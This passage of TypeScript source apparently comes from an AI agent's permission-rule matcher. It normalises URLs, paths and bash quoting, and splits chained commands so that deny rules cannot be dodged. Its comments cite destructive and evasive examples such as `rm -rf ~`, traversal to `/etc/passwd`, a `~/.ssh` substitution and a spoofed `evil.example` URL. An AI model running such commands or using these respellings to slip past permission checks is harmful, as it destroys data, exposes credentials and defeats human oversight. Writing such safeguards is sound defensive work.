      host = host.slice(0, portMatch.index)
    }
    host = host.replace(/\.+$/, '')
    if (port === DEFAULT_PORTS[lowerScheme]) port = ''
    return `${lowerScheme}://${host}${port ? `:${port}` : ''}`
  })
}

/**
 * A web_fetch URL subject in the spelling rule patterns are compared with: read by the
 * WHATWG parser fetch uses (however the http(s) URL is spelled: `https:/host`,
 * `https:\\host`, leading blanks), so the host is the one fetch connects to
 * (`%62locked.example` is `blocked.example`; `https://evil.example\@good.example/` goes
 * to `evil.example`) and `.`/`..` resolve. Then {@link canonicalUrlAuthority}, which is
 * all an unparseable string gets.
 */
function canonicalUrlSubject(subject: string): string {
  let u: URL
  try {
    u = new URL(subject)
  } catch {
    return URL_AUTHORITY_RE.test(subject) ? canonicalUrlAuthority(subject) : subject
  }
  const web = u.protocol === 'http:' || u.protocol === 'https:'
  const auth = URL_AUTHORITY_RE.exec(subject)
  if (!web && !auth) return subject
  // A subject with no path keeps that shape (`https://host`, not `https://host/`) so an
  // exact rule naming it still matches. Read on the text the parser reads (blanks around
  // it and tabs or newlines in it removed): any `/`, `\`, `?`, or `#` after the authority
  // means it has one, and then the parser's reading stands.
  const cleaned = trimC0AndSpace(subject).replace(/[\t\n\r]/g, '')
  const bare = web
    ? /^[a-z][a-z0-9+.-]*:[/\\]*[^/\\?#]*$/i.test(cleaned)
    : subject.length === (auth?.[0].length ?? -1)
  const tail = bare ? '' : `${u.pathname}${u.search}${u.hash}`
  return canonicalUrlAuthority(`${u.protocol}//${u.host}${tail}`)
}

/** `s` without the C0 controls and spaces around it, which the URL parser drops. */
function trimC0AndSpace(s: string): string {
  let start = 0
  let end = s.length
  while (start < end && s.charCodeAt(start) <= 0x20) start++
  while (end > start && s.charCodeAt(end - 1) <= 0x20) end--
  return s.slice(start, end)
}

/**
 * Canonicalize a filesystem-path SUBJECT to the absolute, lexically-normalized
 * location the file tools themselves would act on (same resolution as
 * `resolveInRoots`): `.`/`..` collapsed, `~`/`$HOME` expanded, relative paths
 * anchored at the first root. So equivalent spellings of one location compare
 * equal — a deny can't be dodged by `/tmp/../etc/passwd`, and a relative `allow`
 * rule can't be widened by `src/../../../etc/passwd` climbing out of the tree.
 */
function canonicalizePath(p: string, roots: string[]): string {
  const abs = absoluteTarget(p)
  if (abs !== null) return resolve(abs)
  const base = roots[0] ?? process.cwd()
  return resolve(base, p)
}

/**
 * The canonical absolute form(s) of a path RULE PATTERN (the `*` wildcard survives
 * — it is an ordinary character to the path normalizer). An absolute/home pattern
 * anchors once; a RELATIVE pattern (e.g. `src/*`) is anchored to EACH root, so it
 * matches a file under any workspace root, not just the first.
 */
function candidatePatternPaths(pattern: string, roots: string[]): string[] {
  const abs = absoluteTarget(pattern)
  if (abs !== null) return [resolve(abs)]
  const bases = roots.length ? roots : [process.cwd()]
  return bases.map((b) => resolve(b, pattern))
}

/**
 * Whether a canonicalized path `subject` matches a path rule `rawPattern` (anchored
 * to the roots). Preserves the two special cases {@link patternMatches} enforces
 * on the raw pattern — an empty pattern is inert (matches nothing), and a pure
 * `*`/`**` (or `/`) pattern matches everything — BEFORE anchoring, so an empty
 * match can't be resolved into "the root directory, and everything under it".
 */
function pathPatternMatches(rawPattern: string, roots: string[], subject: string): boolean {
  const raw = rawPattern.trim()
  if (!raw) return false
  if (/^[*/]+$/.test(raw)) return true
  for (const cand of candidatePatternPaths(raw, roots)) {
    if (globMatches(cand, subject)) return true
    // Bare directory prefix: `src` (→ `<root>/src`) covers `<root>/src/a.ts`. Both the
    // host separator and `/`: resolved paths use `\\` on Windows, and a deny on a
    // directory must still fire for the files inside it there.
    if (subject === cand || subject.startsWith(`${cand}${sep}`) || subject.startsWith(`${cand}/`)) return true
  }
  return false
}

/**
 * Whether `subject` matches a permission `pattern`, where `*` is the only wildcard
 * and — unlike a path glob — it spans ANY characters, including `/`. This is the
 * crux for URLs and nested paths: a rule like `https://host/*` or `src/*` must match
 * `https://host/a/b` and `src/a/b.ts`, not just one path segment. A segment-scoped
 * `*` silently under-matches, which for an `allow` rule means needless re-prompts
 * and for a `deny` rule means it fails to fire at all.
 */
function globMatches(pattern: string, subject: string): boolean {
  const re = new RegExp(`^${pattern.split('*').map(escapeRegExp).join('.*')}$`)
  return re.test(subject)
}

/**
 * Whether two patterns in the `*`-only glob language (where `*` matches any run of
 * characters, including empty) share at least one common matching string. Symmetric.
 * Used by rule cleanup to detect when a generalized allow would overlap a deny's
 * command-set — a check a one-directional literal match can't make. O(|a|·|b|) via
 * memoized alignment: at each position, a `*` on either side either matches nothing
 * (advance past it) or absorbs the character the other side contributes (advance the
 * other); two literals must be equal and advance together.
 */
function globsIntersect(a: string, b: string): boolean {
  const memo = new Map<number, boolean>()
  const solve = (i: number, j: number): boolean => {
    if (i === a.length && j === b.length) return true
    if (i === a.length) return b[j] === '*' && solve(i, j + 1)
    if (j === b.length) return a[i] === '*' && solve(i + 1, j)
    const memoKey = i * (b.length + 1) + j
    const cached = memo.get(memoKey)
    if (cached !== undefined) return cached
    let result: boolean
    if (a[i] === '*' || b[j] === '*') result = solve(i + 1, j) || solve(i, j + 1)
    else result = a[i] === b[j] && solve(i + 1, j + 1)
    memo.set(memoKey, result)
    return result
  }
  return solve(0, 0)
}

/**
 * Whether an EXACT rule's `pattern` names `subject` (already canonicalized by kind)
 * itself: the same resolved path (a relative pattern anchored to each root, as for a
 * glob), the same URL with scheme and host case-folded, or the same string. `*` is an
 * ordinary character and nothing extends past the pattern, so an exact `src` covers
 * the directory entry `src` and not `src/a.ts`. A blank pattern is inert, as for a glob.
 */
function exactSubjectMatches(
  kind: ReturnType<typeof subjectKind>,
  pattern: string,
  roots: string[],
  subject: string
): boolean {
  if (!pattern.trim()) return false
  if (kind === 'path') return candidatePatternPaths(pattern, roots).includes(subject)
  if (kind === 'url') return canonicalUrlAuthority(pattern) === subject
  return pattern === subject
}

function patternMatches(pattern: string, subject: string): boolean {
  const p = pattern.trim()
  // An empty pattern matches NOTHING (the rule is inert), not everything — a blank
  // match must never silently auto-approve/deny every call. Use `*` for match-all.
  if (!p) return false
  if (p === '*') return true
  if (globMatches(p, subject)) return true
  // Bare-prefix convenience: a wildcard-free rule also matches at a command (" ") or
  // path/URL ("/") boundary, so `https://host` covers `https://host/x` and `src`
  // covers `src/a.ts` — without forcing the user to append `/*`.
  return subject === p || subject.startsWith(`${p} `) || subject.startsWith(`${p}/`)
}

/**
 * The file-editing tools. Each changes a file's content, so a deny or ask rule naming
 * any one of them is a rule about changing that file, and applies to all of them: a
 * deny on `write_file` for `src/secret/**` that `edit_file` or `apply_patch` could walk
 * past would guard nothing. An allow stays on the one tool it names (see
 * {@link ruleAppliesToTool}).
 */
const FILE_EDIT_TOOLS: ReadonlySet<string> = new Set(['write_file', 'edit_file', 'multi_edit', 'apply_patch', 'notebook_edit'])

/**
 * Whether rule `r` speaks to a call of `toolName`: a rule for every tool (`*` or none),
 * one naming the tool, or a deny or ask naming another file-editing tool (see
 * {@link FILE_EDIT_TOOLS}).
 */
function ruleAppliesToTool(r: PermissionRule, toolName: string): boolean {
  if (!r.tool || r.tool === '*' || r.tool === toolName) return true
  return r.action !== 'allow' && FILE_EDIT_TOOLS.has(r.tool) && FILE_EDIT_TOOLS.has(toolName)
}

/**
 * The verdict the rules give one (non-shell) subject, or null. A matching deny wins
 * wherever it sits ("Always allow" adds rules at the top, which must not shadow a deny);
 * otherwise the first matching allow or ask decides.
 *
 * Subject and patterns are canonicalized by kind ({@link canonicalUrlSubject}; paths
 * resolved against the roots), so a respelling can't dodge a deny or widen an allow. An
 * `exact` rule matches only its literal subject ({@link exactSubjectMatches}).
 */
function matchOne(
  rules: PermissionRule[],
  toolName: string,
  subject: string,
  roots: string[] = []
): PermissionRule['action'] | null {
  const kind = subjectKind(toolName)
  const canonSubject =
    kind === 'url' ? canonicalUrlSubject(subject) : kind === 'path' ? canonicalizePath(subject, roots) : subject
  let first: PermissionRule['action'] | null = null
  for (const r of rules) {
    if (!ruleAppliesToTool(r, toolName)) continue
    const match = r.match ?? ''
    const hit = r.exact
      ? exactSubjectMatches(kind, match, roots, canonSubject)
      : kind === 'path'
        ? pathPatternMatches(match, roots, canonSubject)
        : kind === 'url'
          ? patternMatches(canonicalUrlAuthority(match), canonSubject)
          : patternMatches(match, canonSubject)
    if (!hit) continue
    if (r.action === 'deny') return 'deny'
    first ??= r.action
  }
  return first
}

/**
 * Collapse every whitespace run, quoted or not, and trim: how a deny or ask rule reads
 * a command, so trivial spacing variants match the same rule. An allow reads
 * whitespace the way bash does instead (see {@link literalShellUnits}).
 */
function normalizeShellCommand(s: string): string {
  return s.replace(/\s+/g, ' ').trim()
}

/**
 * Whether `c` is a blank bash splits words on: space, tab, or newline. Other
 * whitespace (`\r`, `\v`, `\f`, a no-break space) is part of a word to bash.
 */
function isShellBlank(c: string): boolean {
  return c === ' ' || c === '\t' || c === '\n'
}

/**
 * `s` without the unquoted blanks (see {@link isShellBlank}) at either end. A quoted
 * or escaped one stays: the space in `find . -delete \ ` is an argument to bash.
 */
function trimShellBlanks(s: string): string {
  let start = 0
  while (start < s.length && isShellBlank(s[start])) start += 1
  let end = start
  for (let i = start; i < s.length; ) {
    const next = readShellSpan(s, i)?.end ?? i + 1
    if (!isShellBlank(s[i])) end = Math.min(next, s.length)
    i = next
  }
  return s.slice(start, end)
}

/** Whether `s` ends in a backslash that escapes nothing, which bash drops. */
function endsInLoneBackslash(s: string): boolean {
  for (let i = 0; i < s.length; ) {
    if (s[i] === '\\' && i === s.length - 1) return true
    i = readShellSpan(s, i)?.end ?? i + 1
  }
  return false
}

/**
 * Shell text as an allow rule saves it: each run of unquoted blanks (see
 * {@link isShellBlank}) becomes one space and those at either end go, while quoted and
 * escaped text, whitespace included, stays as written. So `rm   'my  file'` is saved
 * as `rm 'my  file'`, and `find . -delete \ ` keeps its escaped space. A trailing lone
 * backslash is dropped, since bash drops it too: a saved rule never ends in one (see
 * {@link shellAllowMatches}). {@link literalShellUnits} reads the result as it reads `s`.
 */
function shellRuleText(s: string): string {
  let out = ''
  let gap = false
  for (let i = 0; i < s.length; ) {
    if (isShellBlank(s[i])) {
      gap = out !== ''
      i += 1
    } else if (s[i] === '\\' && i === s.length - 1) {
      i += 1
    } else {
      if (gap) out += ' '
      gap = false
      const end = readShellSpan(s, i)?.end ?? i + 1
      out += s.slice(i, end)
      i = end
    }
  }
  return out
}

/** The single-character escapes of bash's ANSI-C quoting (`$'...'`). */
const ANSI_C_ESCAPES = new Map([
  ['a', '\x07'],
  ['b', '\b'],
  ['e', '\x1b'],
  ['E', '\x1b'],
  ['f', '\f'],
  ['n', '\n'],
  ['r', '\r'],
  ['t', '\t'],
  ['v', '\v'],
  ['\\', '\\'],
  ["'", "'"],
  ['"', '"'],
  ['?', '?']
])

/**
 * The run of hex digits (at most `max`) at `s[i]`, as its value (wrapping at 32 bits,
 * like bash's `int`) and the index past it; `n` is how many digits there were.
 */
function hexRun(s: string, i: number, max: number): { value: number; n: number; end: number } {
  let value = 0
  let n = 0
  while (n < max && i < s.length && /[0-9A-Fa-f]/.test(s[i])) {
    value = (value * 16 + parseInt(s[i], 16)) >>> 0
    n += 1
    i += 1
  }
  return { value, n, end: i }
}

/**
 * Decode the body of a bash ANSI-C quoted string (`$'...'`) the way bash does: the C
 * escapes in {@link ANSI_C_ESCAPES}, octal `\nnn`, hex `\xHH` and `\x{H...}`,
 * `\uHHHH`, `\UHHHHHHHH`, and `\cX` (control-X). An unknown escape keeps its backslash,
 * and a NUL ends the string, as in bash.
 */
function decodeAnsiC(body: string): string {
  let out = ''
  const emit = (code: number): boolean => {
    if (code === 0) return false
    out += String.fromCharCode(code)
    return true
  }
  for (let i = 0; i < body.length; ) {
    if (body[i] !== '\\' || i + 1 >= body.length) {
      out += body[i]
      i += 1
      continue
    }
    const e = body[i + 1]
    i += 2
    const simple = ANSI_C_ESCAPES.get(e)
    if (simple !== undefined) {
      out += simple
    } else if (e >= '0' && e <= '7') {
      let code = Number(e)
      for (let k = 0; k < 2 && i < body.length && body[i] >= '0' && body[i] <= '7'; k++, i++) {
        code = code * 8 + Number(body[i])
      }
      if (!emit(code & 0xff)) break
    } else if (e === 'x') {
      const braced = body[i] === '{'
      const run = hexRun(body, braced ? i + 1 : i, braced ? Infinity : 2)
      if (!braced && run.n === 0) {
        out += '\\x' // no hex digit: kept as written
        continue
      }
      i = braced && body[run.end] === '}' ? run.end + 1 : run.end
      if (!emit(run.value & 0xff)) break
    } else if (e === 'u' || e === 'U') {
      const run = hexRun(body, i, e === 'u' ? 4 : 8)
      const v = run.value
      // A value that is no character (none, a surrogate, past U+10FFFF) stays as written.
      if (run.n === 0 || (v >= 0xd800 && v <= 0xdfff) || v > 0x10ffff) {
        out += body.slice(i - 2, run.end)
      } else if (v === 0) {
        break
      } else {
        out += String.fromCodePoint(v)
      }
      i = run.end
    } else if (e === 'c' && i < body.length) {
      const x = body[i]
      i += x === '\\' && body[i + 1] === '\\' ? 2 : 1 // `\c\\` is control-backslash
      if (!emit(x === '?' ? 0x7f : x.charCodeAt(0) & 0x1f)) break
    } else {
      out += `\\${e}`
    }
  }
  return out
}

/**
 * The ANSI-C quoted string `$'...'` whose `$` is at `s[start]`: its decoded text (see
 * {@link decodeAnsiC}) and the index past its closing quote. A backslash pairs with the
 * next character first, so `\'` does not close it.
 */
function readAnsiCQuote(s: string, start: number): { text: string; end: number } {
  let j = start + 2
  while (j < s.length && s[j] !== "'") j += s[j] === '\\' ? 2 : 1
  return { text: decodeAnsiC(s.slice(start + 2, Math.min(j, s.length))), end: Math.min(j + 1, s.length) }
}

/**
 * The quoted or escaped span of shell text that starts at `s[i]`, read as the shell
 * reads it, and the index past it; null when `s[i]` is an ordinary character. A
 * backslash escapes the next character (and is dropped); single quotes are literal; in
 * double quotes a backslash escapes only `"`, `` ` ``, `$`, and `\`, and a
 * backslash-newline is deleted there (a line continuation, as in bash). A `$'...'`
 * string is decoded (see {@link decodeAnsiC}), and a `$"..."` one reads as the plain
 * double-quoted string (its text untranslated). `$$` is the shell's PID, read as a pair
 * so the `'` after it opens a plain single-quoted string. An unclosed quote runs to the
 * end of `s`.
 */
function readShellSpan(s: string, i: number): { text: string; end: number } | null {
  const c = s[i]
  if (c === '$') {
    if (s[i + 1] === '$') return { text: '$$', end: i + 2 }
    if (s[i + 1] === "'") return readAnsiCQuote(s, i)
    if (s[i + 1] === '"') return readShellSpan(s, i + 1)
    return null
  }
  if (c === '\\') return { text: s[i + 1] ?? '', end: i + 2 }
  if (c === "'") {
    const close = s.indexOf("'", i + 1)
    return close === -1 ? { text: s.slice(i + 1), end: s.length } : { text: s.slice(i + 1, close), end: close + 1 }
  }
  if (c !== '"') return null
  let text = ''
  let j = i + 1
  while (j < s.length && s[j] !== '"') {
    if (s[j] === '\\' && j + 1 < s.length && '"`$\\\n'.includes(s[j + 1])) {
      if (s[j + 1] !== '\n') text += s[j + 1]
      j += 2
    } else {
      text += s[j]
      j += 1
    }
  }
  return { text, end: j + 1 }
}

/**
 * Strip quotes and resolve backslash escapes (see {@link readShellSpan}), so `"rm"`,
 * `r''m`, `\rm`, and `$'\x72m'` all read `rm` and can't dodge a deny like `*rm -rf*`.
 * Applied to both a deny/ask pattern and the command; `*` stays a wildcard. Allow rules
 * use {@link literalShellUnits} instead. Runs per sub-command after
 * {@link splitShellCommand}, so it can't merge two commands or hide a smuggled one.
 */
function dequoteShell(s: string): string {
  let out = ''
  for (let i = 0; i < s.length; ) {
    const span = readShellSpan(s, i)
    out += span ? span.text : s[i]
    i = span ? span.end : i + 1
  }
  return out
}

/**
 * Match a deny or ask pattern against a shell command (an allow uses
 * {@link shellAllowMatches}). `*` matches any run of characters including `/` (a
 * command is not a path — `/` is just a character), so a deny rule like `*rm -rf*`
 * fires on `rm -rf /tmp/x`. Both sides are first reduced past quoting/escaping (see
 * {@link dequoteShell}) so the rule matches on what actually runs, not how it was
 * spelled. Falls back to a prefix match for convenience ("git" matches "git status").
 */
function shellCommandMatches(pattern: string, command: string): boolean {
  // An empty pattern matches nothing (inert rule), not every command — check the
  // raw pattern before dequoting so a stray-quotes pattern can't be treated as `*`.
  if (!pattern.trim()) return false
  const p = normalizeShellCommand(dequoteShell(pattern))
  const c = normalizeShellCommand(dequoteShell(command))
  if (!p) return false
  if (p === '*') return true
  if (globMatches(p, c)) return true
  return c === p || c.startsWith(`${p} `)
}

/**
 * Whether an EXACT shell rule's `pattern` is `command` itself, compared on what runs
 * (dequoted, whitespace collapsed) like {@link shellCommandMatches}, but with `*` an
 * ordinary character and no prefix extension. A blank pattern is inert.
 */
function shellCommandEquals(pattern: string, command: string): boolean {
  if (!pattern.trim()) return false
  return normalizeShellCommand(dequoteShell(pattern)) === normalizeShellCommand(dequoteShell(command))
}

/**
 * Characters that mean the same to the shell quoted or not, in any position: letters,
 * digits, `_ - . / , : + @ % ^`, and anything non-ASCII. Every other character can
 * change what runs once its quotes come off: whitespace splits a word, `* ? [` glob,
 * `~` and `$` expand, `{` brace-expands, `< >` redirect, `=` assigns, `#` comments.
 */
const SHELL_INERT_CHAR = /^[A-Za-z0-9_\-./,:+@%^\u0080-￿]$/

/**
 * How an ALLOW rule reads a shell command: units that join into its canonical text,
 * one-to-one with what runs. {@link dequoteShell} folds respellings together for deny
 * and ask (folding too much only blocks more); an allow approves whatever it folds, so:
 *
 * - Quotes and escapes come off, but a quoted or escaped non-{@link SHELL_INERT_CHAR
 *   inert} character is the unit `\c`, a double-quoted `$` is `"$`, a literal `\` is
 *   `\\` and `"` is `\"`. So `rm '*'` is never `rm *`, nor `rm -rf '~'` `rm -rf ~`.
 * - `$'...'` decodes (`$'\x72m'` is `rm`, `$'*'` is `\*`); `$"..."` may be translated
 *   at run time, so it sits between `"(` and `")` and reads as itself only.
 * - Unquoted blanks ({@link isShellBlank}) collapse to one space, trimmed at the ends;
 *   quoted or escaped whitespace stays (`\ `), so `find . -delete \ ` is never
 *   `find . -delete`. Other whitespace (`\r`, no-break space) is part of a word. A
 *   trailing lone backslash reads as nothing.
 * - An empty-quotes word (`''`, `""`, `$''`) is the unit `""` and never folds away
 *   (`'' rm -rf /` runs no `rm`); empty quotes inside a word add nothing.
 */
function literalShellUnits(text: string): string[] {
  const units: string[] = []
  const literal = (c: string): void => {
    units.push(SHELL_INERT_CHAR.test(c) ? c : `\\${c}`)
  }
  // Where the current word's units start, and whether it holds a quoted span.
  let wordStart = 0
  let quoted = false
  const endWord = (): void => {
    if (quoted && units.length === wordStart) units.push('""')
    quoted = false
  }
  // The double-quoted string opening at `text[i]`; returns the index past its close.
  const doubleQuoted = (i: number): number => {
    for (i += 1; i < text.length && text[i] !== '"'; ) {
      if (text[i] === '\\' && i + 1 < text.length && '"`$\\\n'.includes(text[i + 1])) {
        if (text[i + 1] !== '\n') literal(text[i + 1])
        i += 2
      } else {
        if (text[i] === '$') units.push('"$')
        else literal(text[i])
        i += 1
      }
    }
    return i + 1
  }
  for (let i = 0; i < text.length; ) {
    const c = text[i]
    if (c === '$' && text[i + 1] === '$') {
      units.push('$', '$')
      i += 2
    } else if (c === '$' && text[i + 1] === "'") {
      const q = readAnsiCQuote(text, i)
      for (let k = 0; k < q.text.length; k++) literal(q.text[k])
      quoted = true
      i = q.end
    } else if (c === '$' && text[i + 1] === '"') {
      units.push('"(')
      i = doubleQuoted(i + 1)
      units.push('")')
    } else if (c === '\\') {
      if (i + 1 < text.length) literal(text[i + 1])
      i += 2
    } else if (c === '"') {
      i = doubleQuoted(i)
      quoted = true
    } else if (c === "'") {
      i += 1
      while (i < text.length && text[i] !== "'") {
        literal(text[i])
        i += 1
      }
      quoted = true
      i += 1
    } else if (isShellBlank(c)) {
      endWord()
      if (units.length && units[units.length - 1] !== ' ') units.push(' ')
      wordStart = units.length
      i += 1
    } else {
      units.push(c)
      i += 1
    }
  }
  endWord()
  if (units[units.length - 1] === ' ') units.pop()
  return units
}

/**
 * Any run of whole {@link literalShellUnits} units: a marked `\c` or a `"`-led unit is
 * never split, so a wildcard can't stop inside one and leave the rest of the pattern
 * matching out of step with the command's units.
 */
const SHELL_UNITS_RE = String.raw`(?:[\\"][\s\S]|[^\\"])*`

/** Whether a {@link literalShellUnits} unit is a `*`, which an allow pattern reads as its wildcard. */
function isShellStarUnit(u: string | undefined): boolean {
  return u === '*' || u === '\\*'
}

/**
 * {@link shellCommandMatches} for an ALLOW rule, compared as {@link literalShellUnits},
 * so a quoted `*` or `~` in the command is not the bare one (`rm -rf '~'` never covers
 * `rm -rf ~`). A pattern's `*` is always a wildcard, quoted or not (`git commit -m "*"`
 * covers any message); a literal `*` takes an exact rule.
 *
 * A pattern ending in a lone backslash matches nothing: bash drops it, so a saved
 * `find . -delete \` (from the harmless `find . -delete \ `) would read as
 * `find . -delete`. Houston no longer saves one ({@link shellRuleText}), but older
 * saved rules may hold it.
 */
function shellAllowMatches(pattern: string, command: string): boolean {
  if (!pattern.trim() || endsInLoneBackslash(pattern)) return false
  const p = literalShellUnits(pattern)
  if (!p.length) return false
  const c = literalShellUnits(command).join('')
  let re = ''
  for (const [i, u] of p.entries()) {
    if (!isShellStarUnit(u)) re += escapeRegExp(u)
    else if (!isShellStarUnit(p[i - 1])) re += SHELL_UNITS_RE
  }
  if (new RegExp(`^${re}$`).test(c)) return true
  const prefix = p.join('')
  return c === prefix || c.startsWith(`${prefix} `)
}

/**
 * {@link shellCommandEquals} for an ALLOW rule: the same command read as
 * {@link literalShellUnits}, so an exact `rm '*'` never allows `rm *`. A pattern ending
 * in a lone backslash matches nothing, as in {@link shellAllowMatches}.
 */
function shellAllowEquals(pattern: string, command: string): boolean {
  if (!pattern.trim() || endsInLoneBackslash(pattern)) return false
  const p = literalShellUnits(pattern).join('')
  return p !== '' && p === literalShellUnits(command).join('')
}

/** Whether allow rule `r` (a `run_shell` or any-tool rule) matches one sub-command. */
function shellAllowHits(r: PermissionRule, command: string): boolean {
  const match = r.match ?? ''
  return r.exact ? shellAllowEquals(match, command) : shellAllowMatches(match, command)
}

/**
 * The verdict the rules give a single shell sub-command, or null: a matching deny
 * wherever it sits, else the first matching allow or ask (as {@link matchOne} reads
 * the rules). An allow rule reads the command as written, through
 * {@link literalShellUnits}; a deny or ask rule reads it with all its whitespace
 * collapsed (see {@link normalizeShellCommand}) and through {@link dequoteShell}: a
 * quoted `*`, `~`, or space is the bare one to a deny, never to an allow.
 */
function matchOneShell(rules: PermissionRule[], command: string): PermissionRule['action'] | null {
  const norm = normalizeShellCommand(command)
  let first: PermissionRule['action'] | null = null
  for (const r of rules) {
    if (r.tool && r.tool !== '*' && r.tool !== 'run_shell') continue
    const match = r.match ?? ''
    const hit =
      r.action === 'allow'
        ? shellAllowHits(r, command)
        : r.exact
          ? shellCommandEquals(match, norm)
          : shellCommandMatches(match, norm)
    if (!hit) continue
    if (r.action === 'deny') return 'deny'
    first ??= r.action
  }
  return first
}

/**
 * Best-effort split of a shell command into the simple commands it runs, so a rule must
 * cover EVERY one: splits on `&&`, `||`, `;`, `|`, `&`, newline, and lifts out nested
 * command and process substitution bodies (`$(...)`, backticks, `<(...)`, `>(...)`).
 * It deliberately over-segments (more pieces is stricter), so an allow can't approve a
 * smuggled sub-command. A scanner, not a regex, because bodies nest (`$(rm -rf "(x)")`).
 *
 * Each segment loses its compound scaffolding ({@link stripShellScaffolding}), so
 * `for f in *; do rm -rf ~; done` yields `rm -rf ~`, not `do rm -rf ~`.
 *
 * A line continuation is deleted by bash (`r\<newline>m -rf x` runs `rm -rf x`), so a
 * command holding one is also read joined ({@link joinLineContinuations}) and those
 * extra segments added: a deny fires on either reading, an allow must cover both.
 *
 * A newline inside quotes still splits (stricter for allow; a deny misses only a
 * pattern spanning it, and bash runs that as one word, not `rm`). Tracking quotes here
 * would let a quote in a comment or heredoc desync the reader and hide a command.
 */
export function splitShellCommand(command: string): string[] {
  return shellSegments(command).map((s) => s.text)
}

/** A sub-command {@link splitShellCommand} yields, and where its text came from. */
interface ShellSegment {
  text: string
  /**
   * A substitution was lifted out of this sub-command, leaving a blank where its output
   * goes, so the text no longer shows what bash runs: `cd $(echo ~/).ssh` reads `cd .ssh`.
   */
  lifted: boolean
}

/** {@link splitShellCommand}, with each sub-command's {@link ShellSegment.lifted} flag. */
function shellSegments(command: string): ShellSegment[] {
  const segments: ShellSegment[] = []
  collectShellSegments(command, segments, 0)
  const joined = joinLineContinuations(command)
  if (joined !== command) {
    // The joined reading's sub-commands not already read as written. A duplicate keeps
    // the stricter `lifted` of the two, so neither reading loosens the other.
    const byText = new Map(segments.map((seg) => [seg.text, seg]))
    const more: ShellSegment[] = []
    collectShellSegments(joined, more, 0)
    for (const seg of more) {
      const prior = byText.get(seg.text)
      if (prior) {
        if (seg.lifted) prior.lifted = true
        continue
      }
      segments.push(seg)
      byText.set(seg.text, seg)
    }
  }
  return segments.length ? segments : [{ text: command.trim(), lifted: false }]
}

/**
 * `command` with every line continuation (backslash-newline) deleted, as bash does;
 * backslashes pair left to right (`\\` then newline is no continuation). It also joins
 * ones bash keeps (in single quotes, comments, quoted heredocs), since telling those apart
 * takes a full parser. Safe because callers also keep the reading as written.
 */
function joinLineContinuations(command: string): string {
  return command.replace(/\\[\s\S]/g, (pair) => (pair === '\\\n' ? '' : pair))
}

/**
 * The control operators a command is split on: `||`, `&&`, `;`, newline, `|`, and a
 * lone `&`. An `&` in a redirection (`2>&1`, `>&2`, `<&3`, `&>file`) is not one: bash
 * reads those as redirections, and the operand is a file, never a command.
 */
const SHELL_CONTROL_OPERATOR = /\|\||&&|[;\n|]|(?<![<>])&(?!>)/

/**
 * Where {@link collectShellSegments} lifts a command or process substitution out of a
 * command: at every `$(`, `<(`, `>(`, and backtick, quoted or not.
 */
const SHELL_SUBSTITUTION_OPENER = /\$\(|[<>]\(|`/

/** Cap on substitution nesting so a pathologically deep command can't recurse forever. */
const MAX_SUBST_DEPTH = 32

/**
 * Peel command/process-substitution bodies out of `command` — recursing so a body
 * that itself chains commands or nests further substitutions is fully expanded —
 * then split the residual on the shell control operators. Nested parens are
 * balanced so substitution boundaries are found correctly.
 */
function collectShellSegments(command: string, segments: ShellSegment[], depth: number): void {
  const recurse = (inner: string): void => {
    if (depth < MAX_SUBST_DEPTH) {
      collectShellSegments(inner, segments, depth + 1)
    } else {
      // Too deep to keep expanding — surface the body opaquely so it still can't
      // match a narrow allow rule (over-segment ⇒ stricter, never looser).
      const t = inner.trim()
      if (t) segments.push({ text: t, lifted: false })
    }
  }
  let outer = ''
  const blanks: number[] = [] // where in `outer` a lifted substitution left its blank
  for (let i = 0; i < command.length; ) {
    const two = command.slice(i, i + 2)
    if (two === '$(' || two === '<(' || two === '>(') {
      const close = matchClosingParen(command, i + 1)
      if (close === -1) {
        // Unbalanced (a shell syntax error) — treat the rest as a command body too
        // so nothing hides behind the unterminated opener, then stop scanning.
        recurse(command.slice(i + 2))
        blanks.push(outer.length)
        outer += ' '
        break
      }
      recurse(command.slice(i + 2, close))
      blanks.push(outer.length)
      outer += ' '
      i = close + 1
    } else if (command[i] === '`') {
      const close = command.indexOf('`', i + 1)
      if (close === -1) {
        recurse(command.slice(i + 1))
        blanks.push(outer.length)
        outer += ' '
        break
      }
      recurse(command.slice(i + 1, close))
      blanks.push(outer.length)
      outer += ' '
      i = close + 1
    } else {
      outer += command[i]
      i += 1
    }
  }
  // Split as `outer.split(SHELL_CONTROL_OPERATOR)` would, keeping each part's offsets.
  const operator = new RegExp(SHELL_CONTROL_OPERATOR.source, 'g')
  let start = 0
  const push = (end: number): void => {
    const text = stripShellScaffolding(outer.slice(start, end))
    if (text) segments.push({ text, lifted: blanks.some((b) => b >= start && b < end) })
  }
  for (let m = operator.exec(outer); m !== null; m = operator.exec(outer)) {
    push(m.index)
    start = m.index + m[0].length
  }
  push(outer.length)
}

/** Reserved words / grouping that may precede a command without being one. */
const SHELL_LEAD_KEYWORDS = new Set(['do', 'then', 'else', 'elif', 'if', 'while', 'until', '!', '{', 'time', 'coproc'])
/** Words that close a compound command; a segment starting with one runs nothing. */
const SHELL_CLOSERS = new Set(['done', 'fi', 'esac', '}', ')'])
/** A function-definition head: `name() {` or `function name [()] {`. */
const SHELL_FUNC_DEF = /^(?:function\s+[A-Za-z_][\w.:-]*(?:\s*\(\s*\))?|[A-Za-z_][\w.:-]*\s*\(\s*\))\s*/

/**
 * Strip compound-command scaffolding from one segment: leading reserved words (`do`,
 * `then`, `if`, `!`, `time`, …), a subshell `(` or group `{`, a function head. Returns ''
 * for a segment that runs nothing: a closer (`done`, `fi`, `}`; bash rejects words after
 * one), a bare `else`, or a `for NAME` / `select NAME` header (its substitutions were
 * already lifted out). `case` arms can't be told from commands without a parser, so a
 * case segment stays whole and gated. Only unquoted blanks are trimmed
 * ({@link trimShellBlanks}): `find . -delete \ ` keeps its escaped space.
 */
function stripShellScaffolding(segment: string): string {
  const text = trimShellBlanks(segment)
  const lead = text.trimStart()
  let s = lead
  for (;;) {
    const before = s
    s = s.replace(SHELL_FUNC_DEF, '')
    // A subshell `(cmd`, but not arithmetic `((…))`, which runs no command.
    if (s.startsWith('(') && !s.startsWith('((')) s = s.slice(1).trimStart()
    const word = /^(\S+)(?:\s+|$)/.exec(s)
    if (word && SHELL_LEAD_KEYWORDS.has(word[1])) {
      s = s.slice(word[0].length)
      if (word[1] === 'time') s = s.replace(/^-p(?:\s+|$)/, '')
    }
    if (s === before) break
  }
  const first = /^\S+/.exec(s)?.[0]
  if (!first || SHELL_CLOSERS.has(first)) return ''
  // `for NAME …` / `select NAME …` only; a C-style `for ((…))` header stays gated.
  if (/^(?:for|select)\s+[A-Za-z_]\w*(?:\s|$)/.test(s)) return ''
  return s === lead ? text : s
}

